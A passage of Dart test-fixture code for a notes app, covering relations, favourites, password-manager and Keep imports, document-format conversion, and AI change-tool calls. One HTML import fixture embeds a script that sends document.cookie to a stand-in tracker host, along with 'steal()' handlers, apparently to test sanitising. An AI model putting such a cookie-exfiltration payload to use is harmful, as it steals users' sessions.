  relations.relate(later, anna, RelationKinds.related);
  notes.merge(later, trip);
  read();
  notes.undoMerge(later);
  read();
  // "Holds" (obf-1363) shows after the five kinds before it.
  relations.relate(anna, trip, RelationKinds.holds);
  read();
}

/// What [store] reads of the Relations (obf-1237): what each watched
/// Note shows, the same with Health closed, what each holds, where a
/// Relation may be made and removed.
Map<String, Object> _relationsOf(Store store) {
  final relations = Relations(store);
  List<Object> shown(List<ShownRelation> list) => [
    for (final r in list)
      {
        'id': r.relation.id,
        'holder': r.relation.holder,
        'target': r.relation.target,
        'kind': r.relation.kind,
        'note': r.relation.note,
        'outgoing': r.outgoing,
        'other': r.other.id,
      },
  ];
  final closed = {?_relationIds['health']};
  return {
    'of': {for (final id in _relationWatched) id: shown(relations.of(id))},
    'closed': {
      for (final id in _relationWatched)
        id: shown(relations.of(id, closed: closed)),
    },
    'held': {
      for (final id in _relationWatched)
        id: [for (final r in relations.heldBy(id)) r.id],
    },
    'mayRelate': {
      for (final a in _relationWatched)
        for (final b in _relationWatched)
          if (a != b) '$a $b': relations.mayRelate(a, b),
    },
    'mayRemove': {
      for (final id in _relationWatched) id: relations.mayRemove(id),
    },
  };
}

/// The `relations` scenario read again with a Relation from elsewhere:
/// Ben's Device, a Member of Family, gives Ada's Note "Milk" there a
/// Relation (`ben.jsonl`), which counts for nothing.
Map<String, Object> _relationsForeign(Store writer, Directory out) {
  String id(String name) =>
      _relationIds[name] ?? (throw StateError('no $name'));
  final ben = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 2, 10),
    newKey: () => SigningKey.fromSeed(_restoredSeed),
  )..setLocalSetting('author', 'Ben');
  final reader = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 3),
    newKey: () => SigningKey.fromSeed(_seed),
  );
  try {
    ben.append(
      id('milk'),
      RelationKeys.of('ben'),
      Relation.value(RelationKinds.related, id('trip'), 'Ben was here'),
    );
    _write(File('${out.path}/ben.jsonl'), _log(ben));
    for (final e in [...writer.allEntries(), ...ben.allEntries()]) {
      reader.insert(e);
    }
    return {
      'kinds': RelationKinds.all,
      'closed': [id('health')],
      'reads': _relationReads,
      'ben': ben.deviceId,
      'foreign': _relationsOf(reader),
    };
  } finally {
    ben.close();
    reader.close();
  }
}

/// What the `parts` scenario read after each of its steps (obf-1238).
final _partReads = <Map<String, Object>>[];

/// The Notes of the `parts` scenario each read asks about.
final _partWatched = <String>[];

/// The Area the `parts` scenario reads closed.
String? _partsClosed;

/// The `parts` scenario (obf-1238).
void _partsScenario(Store store) {
  final places = Places(store);
  final notes = Notes(store);
  final relations = Relations(store);
  final health = places.addArea('Health').id;
  final trip = notes.capture('Trip to Rome').id;
  final day1 = notes.capture('Day one: Colosseum').id;
  final day2 = notes.capture('Day two: Vatican').id;
  final day3 = notes.capture('Day three: blisters', place: health).id;
  final italy = notes.capture('Italy').id;
  final anna = notes.capture('Anna').id;
  _partsClosed = health;
  _partWatched
    ..clear()
    ..addAll([trip, day1, day2, day3, italy, anna, 'note:gone']);
  void read() => _partReads.add({
    'entries': store.allEntries().length,
    ..._partsOf(store),
  });
  void refused(void Function() body) {
    try {
      body();
    } on ArgumentError {
      return;
    }
    throw StateError('an order was not refused');
  }

  read();
  for (final day in [day1, day2, day3]) {
    relations.relate(day, trip, RelationKinds.partOf);
  }
  relations.relate(day1, italy, RelationKinds.partOf);
  relations.relate(trip, anna, RelationKinds.related);
  read();
  store.append(
    day2,
    RelationKeys.of('second'),
    Relation.value(RelationKinds.partOf, trip, 'Made at once elsewhere'),
  );
  read();
  relations.orderParts(trip, [day3, day1, day2]);
  read();
  relations.orderParts(trip, [day2, day1]);
  read();
  relations.orderParts(trip, [day2, day1]);
  read();
  refused(() => relations.orderParts(trip, [day1, day1]));
  refused(() => relations.orderParts(trip, [anna]));
  refused(() => relations.orderParts(trip, [trip]));
  store.append(trip, RelationKeys.partsOrder, 'note:gone,,not a note,$day1');
  read();
  notes.trash(day1);
  read();
  notes.restore(day1);
  read();
  store.append(trip, RelationKeys.partsOrder, null);
  read();
  notes.trash(italy);
  read();
}

/// What [store] reads of the parts (obf-1238): each watched Note's parts
/// in order, the same with Health closed, its other Relations, the order
/// it holds and whether its parts may be ordered.
Map<String, Object> _partsOf(Store store) {
  final relations = Relations(store);
  List<Object> shown(List<ShownRelation> list) => [
    for (final r in list) {'id': r.relation.id, 'other': r.other.id},
  ];
  final closed = {?_partsClosed};
  return {
    'parts': {for (final id in _partWatched) id: shown(relations.partsOf(id))},
    'closed': {
      for (final id in _partWatched)
        id: shown(relations.partsOf(id, closed: closed)),
    },
    'related': {
      for (final id in _partWatched) id: shown(relations.relatedOf(id)),
    },
    'order': {for (final id in _partWatched) id: relations.partsOrderOf(id)},
    'mayOrder': {
      for (final id in _partWatched) id: relations.mayOrderParts(id),
    },
  };
}

/// What [store] reads of the stars (obf-1208): what is starred, the place
/// Favourites, the same with Health closed, and where a star may be set.
Map<String, Object> _favouritesOf(Store store) {
  Map<String, Object> shown(Favourites favourites) => {
    'areas': [for (final a in favourites.areas) a.id],
    'topics': [for (final t in favourites.topics) t.id],
    'notes': [for (final n in favourites.notes) n.id],
  };
  return {
    'starred': store.starredIds().toList()..sort(),
    'favourites': shown(store.favourites()),
    'closed': shown(store.favourites(closed: {?_favouriteIds['health']})),
    'may': {for (final id in _favouriteWatched) id: store.mayStar(id)},
  };
}

/// The `favourites` scenario read again with stars from elsewhere: the
/// writer's second Device, paired as its own, stars Kitchen and takes the
/// star off the Note filed nowhere (`desk.jsonl`); Ben's Device, as a
/// modified app in the Shared Area would and later, stars the Note of
/// Family and Family and takes the star off the Note of Kitchen
/// (`ben.jsonl`), which counts for nothing.
Map<String, Object> _favouritesForeign(Store writer, Directory out) {
  String id(String name) =>
      _favouriteIds[name] ?? (throw StateError('no $name'));
  final desk = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 2, 9),
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  final ben = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 2, 10),
    newKey: () => SigningKey.fromSeed(_restoredSeed),
  )..setLocalSetting('author', 'Ben');
  final reader = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 3),
    newKey: () => SigningKey.fromSeed(_seed),
  );
  try {
    desk.append(StarKeys.of(id('kitchen')), StarKeys.starred, StarKeys.on);
    desk.append(StarKeys.of(id('passport')), StarKeys.starred, null);
    ben.append(StarKeys.of(id('milk')), StarKeys.starred, StarKeys.on);
    ben.append(StarKeys.of(id('family')), StarKeys.starred, StarKeys.on);
    ben.append(StarKeys.of(id('recipe')), StarKeys.starred, null);
    _write(File('${out.path}/desk.jsonl'), _log(desk));
    _write(File('${out.path}/ben.jsonl'), _log(ben));
    for (final e in [
      ...writer.allEntries(),
      ...desk.allEntries(),
      ...ben.allEntries(),
    ]) {
      reader.insert(e);
    }
    reader.rememberDevice(
      PairedDevice(
        id: desk.deviceId,
        name: 'Desk',
        fingerprint: '',
        host: null,
        port: null,
        lastSync: DateTime.utc(2026, 1, 2, 12),
      ),
    );
    return {
      'closed': [id('health')],
      'reads': _favouriteReads,
      'desk': desk.deviceId,
      'ben': ben.deviceId,
      'foreign': _favouritesOf(reader),
    };
  } finally {
    desk.close();
    ben.close();
    reader.close();
  }
}

/// The ids each step of the `help` scenario made.
final _helpMade = <List<String>>[];

/// The Profile id the `help-aliases` scenario's phone made, the one kept.
const _helpAliasKept = '000000000000000000000000000000f1';

/// The phone's Profile the `help-aliases` scenario's computer takes over:
/// named by the user, so a Profile with the defaults takes it without a
/// question, signed by the joiner's key.
Map<String, Object?> _helpAliasProfile() {
  final joiner = SigningKey.fromSeed(_joinerSeed);
  final record = const Profile(
    id: _helpAliasKept,
    name: 'Ada L.',
    version: 3,
  ).encode();
  return SignedProfile(
    record: record,
    signer: joiner.publicBase64,
    sig: joiner.sign(profileRecordBytes(record)),
    first: joiner.publicBase64,
    keys: const [],
    aliases: const [],
    fresh: false,
  ).toJson();
}

/// The texts of the `help` scenario, as an English and a German Device
/// write them.
final _helpEnglish = HelpTexts(
  areaName: 'Old Brain Fix',
  whatsNewTitle: (v) => "What's new in $v",
  whatsNewGuide: 'In the guide',
);
final _helpGerman = HelpTexts(
  areaName: 'Old Brain Fix',
  whatsNewTitle: (v) => 'Neu in $v',
  whatsNewGuide: 'In der Anleitung',
);
const _helpBundle = {
  '0.5.0': {
    'en': 'Added\n• More.',
    'de': 'Neu\n• Mehr.',
    // Its links to the guide (obf-1248): 0.5.0's What's new is formatted.
    'guide:en':
        'calendar-apps#see-your-family-calendar-on-the-agenda See your '
        'family calendar on the Agenda\n'
        'routines-and-agenda#use-your-calendar Use [your] calendar',
    'guide:de':
        'calendar-apps#deinen-familienkalender-in-der-agenda-sehen Deinen '
        'Familienkalender in der Agenda sehen',
  },
  '0.4.0': {'en': 'Added\n• Help Notes.', 'de': 'Neu\n• Hilfe-Notizen.'},
  '0.4.1': {'en': 'Fixed\n• A thing.', 'de': 'Behoben\n• Eine Sache.'},
};

Map<String, Object?>? _earlierJson(EarlierImport? e) => e == null
    ? null
    : {
        'areaId': e.areaId,
        'areaName': e.areaName,
        'at': e.at.toUtc().toIso8601String(),
        'held': e.held,
      };

Map<String, Object?> _summary(ImportSummary s) => {
  'already': s.already,
  'areaId': s.areaId,
  'checklists': s.checklists,
  'missing': s.missing,
  'notPhoto': s.notPhoto,
  'notText': s.notText,
  'notes': s.notes,
  'photos': s.photos,
  'skipped': s.skipped,
  'tooLarge': s.tooLarge,
  'trashed': s.trashed,
};

/// The CSV files the `passwords` scenario imports (obf-1199), in order,
/// by their names: an export of each password manager, and one file that
/// is none.
const _passwordExports = [
  (
    'Chrome Passwords.csv',
    '\uFEFFname,url,username,password,note\n'
        'Example,https://www.example.com/login,emil,geheim,"Line one\n'
        'says ""hi"", too"\n'
        ',android://AbC-_x==@com.example.app/,,pin1234,\n'
        'No secret,,someone,,\n'
        ',,,,\n',
  ),
  (
    'logins.csv',
    '"url","username","password","httpRealm","formActionOrigin","guid",'
        '"timeCreated","timeLastUsed","timePasswordChanged"\n'
        '"https://www.firefox.example","ann","fx-pw","",'
        '"https://www.firefox.example","{a1b2}","1700000000000",'
        '"1700000000000","1700000000000"\n',
  ),
  (
    'Passwords.csv',
    'Title,URL,Username,Password,Notes,OTPAuth\n'
        'apple.example (ann),https://apple.example/,ann,ap-pw,Shared with Bo,'
        'otpauth://totp/apple.example:ann?secret=JBSWY3DPEHPK3PXP'
        '&issuer=apple.example\n',
  ),
  (
    'bitwarden_export.csv',
    'folder,favorite,type,name,notes,fields,reprompt,login_uri,'
        'login_username,login_password,login_totp\n'
        'Mail,1,login,Webmail,"Old account","PIN: 1234\nCode: 9",0,'
        '"https://a.example,androidapp://com.example.mail, https://a.example",'
        ' emil ,"p,w ""q""",JBSWY3DPEHPK3PXP\n'
        ',,note,Shopping list,milk,,0,,,,\n'
        ',,login,Bank,,,0,https://bank.example,,"two\nlines",\n',
  ),
  (
    'Database.csv',
    '"Group","Title","Username","Password","URL","Notes","TOTP","Icon",'
        '"Last Modified","Created"\n'
        '"Root/Work","Intranet","emil","kx-pw","https://intranet.example",'
        '"","otpauth://totp/Intranet:emil?secret=JBSWY3DPEHPK3PXP&period=30'
        '&digits=6&issuer=Intranet","0","2024-01-01T00:00:00Z",'
        '"2024-01-01T00:00:00Z"\n',
  ),
  (
    'KeePass.csv',
    '"Account","Login Name","Password","Web Site","Comments"\n'
        '"Bank","emil","kp-pw","https://bank.example","Branch Mitte"\n',
  ),
  ('Shopping.csv', 'item,count\nmilk,2\n'),
];

/// What the `passwords` scenario made (obf-1199): the files in the order
/// imported, what each Import came to, and every Login with its Area and
/// fields, by its id.
Map<String, Object?> _passwordsMade(Store store) {
  final logins = Logins(store);
  final notes = Notes(store);
  final ids = store.entitiesOfType(NoteKeys.typeNote).toList()..sort();
  return {
    'files': [for (final (name, _) in _passwordExports) name],
    'imports': [
      for (final s in _imported)
        {
          'areaId': s.areaId,
          'export': s.passwordExport?.name,
          'noSecret': s.noSecret,
          'notLogin': s.notLogin,
          'notPasswords': s.notPasswords,
          'notText': s.notText,
          'notes': s.notes,
          'skipped': s.skipped,
          'tooLarge': s.tooLarge,
        },
    ],
    'logins': [
      for (final id in ids)
        if ((logins.byNote(id), notes.byId(id)) case (
          final login?,
          final note?,
        ))
          {
            'addresses': login.addresses,
            'area': note.place,
            'description': NoteKinds.description(note.text),
            'id': id,
            'name': NoteKinds.name(note.text),
            'oneTimeCode': login.oneTimeCode,
            'password': login.password,
            'username': login.username,
          },
    ],
  };
}

/// The Takeout the `keep` scenario imports, as an app hands its entries
/// over.
List<ImportFile> _keepTakeout() {
  ImportFile text(String path, String text) =>
      ImportFile(path, null, Uint8List.fromList(utf8.encode(text)));
  return [
    text('Takeout/archive_browser.html', '<html></html>'),
    text(
      'Takeout/Fit/Walk.json',
      '{"title":"Walk","createdTimestampUsec":1709280000000000}',
    ),
    text('Takeout/Keep/Labels.txt', 'Errands\nHome Garden\n2024\nshopping\n'),
    text(
      'Takeout/Keep/Dentist.json',
      '{"color":"DEFAULT","isTrashed":false,"isPinned":true,'
          '"isArchived":false,'
          '"textContent":"Tuesday 9:00\\nbring the X-ray #errands",'
          '"textContentHtml":"<p dir=\\"ltr\\">Tuesday 9:00</p>",'
          '"title":"Dentist","userEditedTimestampUsec":1717320600000000,'
          '"createdTimestampUsec":1709280000000250,'
          '"labels":[{"name":"Errands"},{"name":"Home Garden"},'
          '{"name":"2024"}],'
          '"attachments":[{"filePath":"1a2b3c.png","mimetype":"image/png"},'
          '{"filePath":"4d5e6f.jpeg","mimetype":"image/jpeg"},'
          '{"filePath":"gone.jpg","mimetype":"image/jpeg"},'
          '{"filePath":"7a8b9c.3gp","mimetype":"audio/3gpp"}]}',
    ),
    text('Takeout/Keep/Dentist.html', '<html><body>Dentist</body></html>'),
    ImportFile('Takeout/Keep/1a2b3c.png', null, Uint8List.fromList(_keepPng)),
    ImportFile(
      'Takeout/Keep/4d5e6f.jpg',
      null,
      Uint8List.fromList(const [0xff, 0xd8, 0xff, 0xd9]),
    ),
    ImportFile(
      'Takeout/Keep/7a8b9c.3gp',
      null,
      Uint8List.fromList(const [0, 0, 0, 0x18]),
    ),
    text(
      'Takeout/Keep/Groceries.json',
      '{"color":"GREEN","isTrashed":false,"isPinned":false,'
          '"isArchived":false,"title":"Groceries",'
          '"userEditedTimestampUsec":1736510400000000,'
          '"createdTimestampUsec":1730827800000000,'
          '"listContent":[{"textHtml":"Milk","text":"Milk","isChecked":true},'
          '{"textHtml":"Eggs","text":"Eggs","isChecked":false},'
          '{"text":"Über-Brot","isChecked":false},'
          '{"text":" ","isChecked":true}],'
          '"labels":[{"name":"shopping"}]}',
    ),
    text(
      'Takeout/Keep/Locker.json',
      '{"isTrashed":false,"isArchived":true,"title":"",'
          '"textContent":"Locker code 4711\\n",'
          '"userEditedTimestampUsec":1692081900000000,'
          '"createdTimestampUsec":0}',
    ),
    text(
      'Takeout/Keep/Old idea.json',
      '{"isTrashed":true,"title":"Old idea","textContent":"gone",'
          '"userEditedTimestampUsec":1692081900000000,'
          '"createdTimestampUsec":1692081900000000}',
    ),
    text('Takeout/Keep/Broken.json', '{"title":"Broken",'),
  ];
}

/// A PNG of one transparent pixel.
const _keepPng = [
  0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, //
  0x49, 0x48, 0x44, 0x52, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, //
  0x08, 0x06, 0x00, 0x00, 0x00, 0x1f, 0x15, 0xc4, 0x89, 0x00, 0x00, 0x00, //
  0x0a, 0x49, 0x44, 0x41, 0x54, 0x78, 0x9c, 0x63, 0x00, 0x01, 0x00, 0x00, //
  0x05, 0x00, 0x01, 0x0d, 0x0a, 0x2d, 0xb4, 0x00, 0x00, 0x00, 0x00, 0x49, //
  0x45, 0x4e, 0x44, 0xae, 0x42, 0x60, 0x82, //
];

/// The documents the `import-formats` scenario imports, as an app hands
/// them over: each its name, when it was last changed and its text.
final _documents = <(String, DateTime?, String)>[
  (
    'Garden notes.adoc',
    DateTime.utc(2025, 4, 2, 7, 15),
    '= Garden notes\n'
        ':author: Ada\n'
        '\n'
        '== Planting\n'
        'Plant *tomatoes* and _basil_ in `bed 2`, see '
        'https://example.org/garden_plan[the plan^].\n'
        'Water **every**morning +\n'
        'and [.line-through]#never# at noon, Grüße 😀.\n'
        '\n'
        '* Seeds\n'
        '** Carrots\n'
        '. First\n'
        '. Second\n'
        '\n'
        '[source,python]\n'
        '----\n'
        'print("**not bold**")\n'
        '----\n'
        '\n'
        '____\n'
        'A quote with *bold*.\n'
        '____\n'
        '\n'
        'include::secret.adoc[]\n'
        'image::https://example.org/photo.png[A photo]\n'
        '\n'
        'NOTE: Keep the hose coiled.\n'
        '\n'
        '|===\n'
        '|Plant |Month\n'
        '\n'
        '|Tomato\n'
        '|May\n'
        '|Basil |June\n'
        '|===\n'
        '\n'
        '=== Deeper\n'
        '// a comment\n',
  ),
  (
    'week.org',
    DateTime.utc(2025, 4, 2, 7, 15),
    '#+TITLE: Week plan\n'
        '#+AUTHOR: Ada\n'
        '* TODO Shopping :errands:\n'
        '  - milk and *butter*\n'
        '  - [ ] /fresh/ bread\n'
        '    - rye\n'
        '  1. first\n'
        '  2) second\n'
        '** Notes\n'
        'Call =Bob= about the +old+ ~car~, see '
        '[[https://example.org/a_b][the page]] or [[file:other.org][other]].\n'
        '*** Deeper heading\n'
        ':PROPERTIES:\n'
        ':ID: 1234\n'
        ':END:\n'
        '#+BEGIN_SRC shell\n'
        '  echo "hi"\n'
        '  ,* not a heading\n'
        '#+END_SRC\n'
        '#+begin_quote\n'
        'Be kind.\n'
        '#+end_quote\n'
        '#+INCLUDE: "secret.org"\n'
        '| Name | Age |\n'
        '|------+-----|\n'
        '| Ann  | 3   |\n'
        '# a comment\n'
        '_underlined_ line\\\\\n'
        'https://example.org/x_y is bare.\n',
  ),
  (
    'Recipes.rst',
    DateTime.utc(2025, 1, 20, 18),
    '==========\n'
        'Recipes\n'
        '==========\n'
        '\n'
        'Soup 🍲\n'
        '======\n'
        '\n'
        'Cut **onions** and *carrots*, use ``salt``. See '
        '`the site <https://example.org/soup>`_ or `Notes`_.\n'
        '\n'
        '- one\n'
        '- two\n'
        '\n'
        '  - deep\n'
        '\n'
        '#. auto\n'
        '#. auto again\n'
        '\n'
        'Example::\n'
        '\n'
        '    print("x")\n'
        '\n'
        '.. code-block:: python\n'
        '   :linenos:\n'
        '\n'
        '   def f():\n'
        '       return 1\n'
        '\n'
        '.. include:: secret.rst\n'
        '.. note:: Keep warm.\n'
        '\n'
        'Küche\n'
        '-----\n'
        '\n'
        'Third level\n'
        '~~~~~~~~~~~\n'
        '\n'
        '+------+-----+\n'
        '| Name | Qty |\n'
        '+======+=====+\n'
        '| Egg  | 2   |\n'
        '+------+-----+\n'
        '\n'
        ':Author: Ada\n'
        'Escaped \\*star\\* and :role:`text`.\n',
  ),
  (
    'Trip.HTML',
    DateTime.utc(2024, 12, 24, 16, 30),
    '<!DOCTYPE html>\n'
        '<html><head><title>Trip &amp; tour</title>'
        '<style>p { color: red }</style>\n'
        '<script>fetch("https://tracker.example/?" + document.cookie)</script>'
        '</head>\n'
        '<body onload="steal()">\n'
        '<h1>Trip   <em>north</em></h1>\n'
        '<p>Pack <b>boots </b>and <a href="https://example.org/?a=1&amp;b=2">'
        'the map</a>, not <a href="javascript:steal()">this</a>.<br>'
        'Costs &euro; 12 &copy; &#x1F600; &bogus;</p>\n'
        '<!-- a comment -->\n'
        '<ul><li>Socks<ul><li>Wool</li></ul></li><li><p>Hat</p></li></ul>\n'
        '<ol start="3"><li>Three</li><li>Four</li></ol>\n'
        '<blockquote><p>Quoted *stars*</p></blockquote>\n'
        '<pre><code class="language-sh">ls -l\n  cd ~\n</code></pre>\n'
        '<table><tr><th>Day</th><th>A|B</th></tr>'
        '<tr><td>1</td><td><code>x|y</code></td></tr></table>\n'
        '<h3>Small heading</h3>\n'
        '<img src="https://tracker.example/pixel.png" alt="A fjord">\n'
        '<div>one</div><div>two <s>gone</s></div>\n'
        '</body></html>\n',
  ),
  ('Packing.htm', null, '<title>Packing</title><p>Socks</p>'),
  (
    'Old notes.asciidoc',
    DateTime.utc(2024, 12, 24, 16, 30),
    'A line with a #hashtag and *bold*.\n',
  ),
  ('key.ASC', DateTime.utc(2024, 3, 1), '-----BEGIN NOTE-----\nplain\n'),
  ('Plain.md', DateTime.utc(2025, 2, 2), '# Plain\n*kept* as written\n'),
  ('slides.pdf', DateTime.utc(2025, 2, 2), '%PDF-1.4'),
];

/// What the cores read each of [_documents] as, in the order handed
/// over: the title and the Markdown of each document of another tool.
List<Map<String, Object?>> _documentsRead() => [
  for (final (name, at, text) in _documents)
    {
      'modified': at?.toIso8601String(),
      'name': name,
      if (ImportFormats.ofExtension(
            name.substring(name.lastIndexOf('.') + 1).toLowerCase(),
          )
          case final format?)
        'read': {
          'text': ImportFormats.read(format, text).text,
          'title': ImportFormats.read(format, text).title,
        },
    },
];

/// The folder the `import` scenario imports, as an app hands it over.
List<ImportFile> _importFolder() {
  ImportFile file(String name, DateTime? at, List<int> bytes) =>
      ImportFile(name, at, Uint8List.fromList(bytes));
  ImportFile text(String name, DateTime? at, String text) =>
      file(name, at, utf8.encode(text));
  final evening = DateTime.utc(2024, 11, 5, 17, 30, 0, 123);
  final newYear = DateTime.utc(2025);
  return [
    file('Shopping.md', DateTime.utc(2025, 3, 1, 8), [
      0xef,
      0xbb,
      0xbf,
      ...utf8.encode('# Shopping\r\n- **milk** and ~~bread~~\r\n- ☐ eggs\r\n'),
    ]),
    text('dentist.txt', evening, 'Tuesday 9:00\nbring the X-ray\n'),
    file('Müller.txt', evening, [
      ...utf8.encode('Herr M'),
      0xfc,
      ...utf8.encode('ller '),
      0x80,
      ...utf8.encode(' 12,50\r\n'),
    ]),
    text('😀.txt', newYear, 'emoji'),
    text('～.txt', newYear, 'tilde'),
    text(
      'notes/Ideas 2*3.md',
      null,
      '> *quoted*\n`code` [link](https://x.org)',
    ),
    text('later.txt', DateTime.utc(2030), 'Written later'),
    text('Empty.md', DateTime.utc(2025, 2, 1), ''),
    text('.hidden.md', newYear, 'hidden'),
    file('photo.png', newYear, [0x89, 0x50, 0x4e, 0x47]),
    file('wide.txt', newYear, [0xff, 0xfe, 0x41, 0x00]),
    file('big.txt', newYear, List.filled(Imports.maxFileBytes + 1, 0x61)),
  ];
}

Store _store() {
  _tick = DateTime.utc(2026, 1, 1, 10);
  _held = null;
  var ids = 0;
  Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
  final store = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_seed),
  );
  store.setLocalSetting('author', 'Ada');
  return store;
}

/// The change tools of the phone's Ask (obf-1288,
/// `ask-changes/ask_changes.json`): each called on Ada's log at a held
/// clock, ids counted from 0xa01, as the desktop core's AI port answers
/// them into its AI Task; the outputs and the drafts the desktop core
/// must hand out the same.
void _askChangesFixture(Directory root) {
  final out = Directory('${root.path}/ask-changes')
    ..createSync(recursive: true);
  final store = _store();
  try {
    final places = Places(store);
    final notes = Notes(store);
    final routines = Routines(store);
    final home = places.addArea('Home');
    final garden = places.addTopic(home.id, 'Garden');
    final health = places.addArea('Health');
    final twin = _arrivedArea(store, 'Home ');
    final diary = places.addArea('Diary');
    store.setHiddenFromAi(diary.id, true);
    final milk = notes.capture('Milk\nTwo litres', place: home.id);
    final dentist = notes.capture('Dentist');
    final amend = notes.amend(dentist.id, 'Friday maybe');
    store.append(dentist.id, NoteKeys.location, '52.52,13.40');
    final roses = notes.capture('Roses', place: garden.id);
    final old = notes.capture('Old roses');
    final pills = notes.capture('Pills');
    final routine = routines.spawn(
      pills.id,
      Schedule(
        start: Day(2026, 1, 1),
        times: [ClockTime(8, 0)],
        rule: Recurrence.parse('FREQ=DAILY'),
      ),
    );
    final gone = routines.spawn(
      pills.id,
      Schedule(start: Day(2026, 1, 5), times: [ClockTime(20, 0)]),
    );
    routines.trash(gone.id);
    final bank = notes.capture('Bank\nuser: ada');
    final trashed = notes.capture('Old plan');
    notes.trash(trashed.id);
    final secret = notes.capture('Blood results', place: health.id);
    store.setHiddenFromAi(secret.id, true);
    final starred = notes.capture('Recipes');
    store.setStarred(starred.id, true);
    // What the change tools of obf-1355 work on: a Code text, Tallies and
    // a Session with a Tally Hidden from AI in its pool, Checklists and a
    // Shopping List, a Frog, Notes in Relations and parts, Persons, an
    // Account.
    final code = notes.capture('fn main() {}', format: TextFormats.code);
    final tallies = Tallies(store);
    final squats = notes.capture('Squats');
    final reps = tallies.addField(squats.id, name: 'Reps');
    final weight = tallies.addField(squats.id, name: 'Weight', unit: 'kg');
    final plank = notes.capture('Plank');
    tallies.addField(plank.id, name: 'Seconds', unit: 's');
    final scale = notes.capture('Scale', place: diary.id);
    tallies.addField(scale.id, name: 'Weight', unit: 'kg');
    final legs = notes.capture('Leg day');
    Sessions(store).make(
      legs.id,
      pool: [squats.id, scale.id],
      count: 1,
      rule: SessionRule.rolling,
    );
    final workout = notes.capture('Workout');
    final checklists = Checklists(store);
    final tools = notes.capture('Tools:\nHammer\nSaw\nDrill\nTape');
    checklists.makeFromText(tools.id);
    final toolLines = [
      for (final l in checklists.byNote(tools.id)?.lines ?? const <Line>[])
        l.id,
    ];
    final errands = notes.capture('Errands:\nPost office');
    checklists.makeFromText(errands.id);
    final oldList = notes.capture('Old list:\nA\nB');
    checklists.makeFromText(oldList.id);
    final packing = notes.capture('Packing:\nPassport\nTickets');
    final groceries = notes.capture('Groceries:\nBread\nMilk');
    ShoppingLists(store).makeFromText(groceries.id);
    final bread = ShoppingLists(store)
        .byNote(groceries.id, _europe)
        ?.lines
        .first
        .id;
    final taxes = notes.capture('Tax return');
    final chores = notes.capture('Clean the attic');
    Frogs(store).spawn(chores.id);
    final relations = Relations(store);
    final trip = notes.capture('Trip to Rome');
    final hotel = notes.capture('Hotel');
    final day1 = notes.capture('Day one');
    final day2 = notes.capture('Day two');
    relations.relate(day1.id, trip.id, RelationKinds.partOf);
    relations.relate(day2.id, trip.id, RelationKinds.partOf);
    final related = relations.relate(day1.id, hotel.id, RelationKinds.related);
    final persons = PersonNotes(store);
    final ada = notes.capture('Ada Lovelace');
    final charles = persons.add('Charles Babbage');
    final keepPerson = persons.add('Grace Hopper');
    final gonePerson = persons.add('Grace M. Hopper');
    routines.spawn(
      gonePerson,
      Schedule(start: Day(2026, 1, 4), times: [ClockTime(18, 0)]),
    );
    final household = notes.capture('Household');
    final giro = notes.capture('Giro');
    AccountNotes(store).make(giro.id, 'EUR');
    final refund = notes.capture('Refund to Charles');
    final log = StringBuffer();
    for (final entry in store.allEntries()) {
      log.writeln(jsonEncode(entry.toJson()));
    }
    _write(File('${out.path}/notes.jsonl'), log.toString());
    _held = _tick;
    var ids = 0xa00;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    final calls = <(String, Map<String, Object?>)>[
      ('capture_note', {'text': 'Call the bank\nabout the card'}),
      (
        'capture_note',
        {'text': 'Seeds', 'place': garden.id, 'textFormat': 'plain'},
      ),
      ('edit_note', {'id': milk.id, 'text': 'Milk\nOat milk, two litres'}),
      ('amend_note', {'id': milk.id, 'text': 'Or soy'}),
      ('edit_section', {'id': amend.id, 'text': 'Friday at 9:00'}),
      ('file_note', {'id': dentist.id, 'place': health.id}),
      ('merge_notes', {'id': old.id, 'into': roses.id}),
      ('set_importance', {'id': dentist.id, 'importance': 'important'}),
      ('set_text_format', {'id': milk.id, 'format': 'markdown'}),
      ('remove_captured', {'id': dentist.id, 'detail': 'place'}),
      ('restore_note', {'id': trashed.id}),
      ('add_area', {'name': 'Car'}),
      ('add_topic', {'area': health.id, 'name': 'Teeth'}),
      ('rename_place', {'id': garden.id, 'name': 'Backyard'}),
      ('set_area_colour', {'id': health.id, 'colour': 'green'}),
      ('set_area_icon', {'id': health.id, 'icon': 'health'}),
      ('set_topic_icon', {'id': garden.id, 'icon': 'garden'}),
      ('merge_places', {'id': twin, 'into': home.id}),
      (
        'add_routine',
        {
          'note': dentist.id,
          'start': '2026-01-09',
          'times': ['09:00'],
        },
      ),
      (
        'add_routine',
        {
          'text': 'Water the plants',
          'start': '2026-01-02',
          'times': <String>[],
          'rule': 'FREQ=WEEKLY;BYDAY=SA',
        },
      ),
      (
        'reschedule_routine',
        {
          'id': routine.id,
          'start': '2026-01-01',
          'times': ['07:30'],
          'rule': 'FREQ=DAILY',
        },
      ),
      ('set_renag', {'id': routine.id, 'minutes': 10}),
      ('set_escalation', {'id': routine.id, 'after': 3}),
      ('set_sound', {'id': routine.id, 'sound': 'bell'}),
      (
        'set_heads_ups',
        {
          'id': routine.id,
          'minutes': [10, 60],
        },
      ),
      ('restore_routine', {'id': gone.id}),
      (
        'make_login',
        {
          'id': bank.id,
          'password': 'kiwi-42',
          'addresses': ['bank.example'],
          'oneTimeCode': 'JBSW Y3DP EHPK 3PXP',
        },
      ),
      ('set_login', {'id': bank.id, 'username': 'ada.l'}),
      ('set_favourite', {'id': health.id, 'favourite': true}),
      ('set_favourite', {'id': starred.id, 'favourite': false}),
      ('trash_routine', {'id': routine.id}),
      ('trash_note', {'id': roses.id}),
      ('delete_place', {'id': garden.id, 'notesGo': 'area'}),
      // The change tools of obf-1355.
      ('set_code_language', {'id': code.id, 'language': 'source.rust'}),
      (
        'make_tally',
        {
          'id': workout.id,
          'fields': [
            {'name': 'Push-ups', 'target': 20},
            {'name': 'Stretched', 'check': true},
          ],
          'bar': 'week',
